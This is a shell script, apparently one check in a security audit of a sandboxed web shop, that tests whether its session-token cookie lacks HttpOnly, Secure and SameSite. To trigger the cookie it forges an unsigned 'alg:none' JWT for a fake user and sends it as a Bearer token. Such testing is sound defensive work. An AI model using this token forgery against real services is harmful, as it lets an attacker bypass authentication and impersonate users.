#!/bin/sh
# G10 — cookie `token` definido por res.cookie('token', token) sem opcoes
# (lib/insecurity.ts:46): sem HttpOnly, sem Secure, sem SameSite. O token de
# sessao (JWT) vira legivel por JavaScript (XSS) e nao tem protecao CSRF.
#
# res.cookie so dispara em updateAuthenticatedUsers quando o token NAO esta no
# tokenMap em memoria. Um token valido de login ja entra no mapa (login.ts:20),
# logo nunca re-seta o cookie. Para observar o Set-Cookie de forma deterministica
# forjamos um token alg:none (jws 0.2.6 aceita; ver G06): data!=undefined, nao
# esta no mapa -> jwt.verify ok -> put + res.cookie('token', token).
set -u

BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"

b64url() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '=\n'; }

HDR='{"typ":"JWT","alg":"none"}'
PAY='{"data":{"id":9999,"email":"g10@evil.test","role":"customer"},"iat":1}'
TOKEN="$(b64url "$HDR").$(b64url "$PAY")."

echo "# GET $BASE/api/Products com Bearer (dispara updateAuthenticatedUsers -> res.cookie)"
HDRS="$(curl -s -D - -o /dev/null \
  "$BASE/api/Products" \
  -H "Authorization: Bearer $TOKEN")"

SETCOOKIE="$(printf '%s' "$HDRS" | grep -i '^set-cookie:' | grep -i 'token=')"

echo "# ---- response headers ----"
printf '%s\n' "$HDRS" | grep -i '^set-cookie:' || true
echo "# ---------------------------"

if [ -z "$SETCOOKIE" ]; then
  echo "# PREP FAIL: nenhum Set-Cookie token= na resposta (trigger nao disparou)"
  exit 2
fi

MISSING=""
printf '%s' "$SETCOOKIE" | grep -iq 'HttpOnly' || MISSING="$MISSING HttpOnly"
printf '%s' "$SETCOOKIE" | grep -iq 'Secure'   || MISSING="$MISSING Secure"
printf '%s' "$SETCOOKIE" | grep -iq 'SameSite' || MISSING="$MISSING SameSite"

if [ -n "$MISSING" ]; then
  echo "# VULN: cookie 'token' sem atributos:$MISSING"
  echo "# -> JWT de sessao exposto a JS (sem HttpOnly) e sem defesa CSRF (sem SameSite)"
  exit 0
fi

echo "# defesa resistiu: cookie com HttpOnly+Secure+SameSite"
exit 3
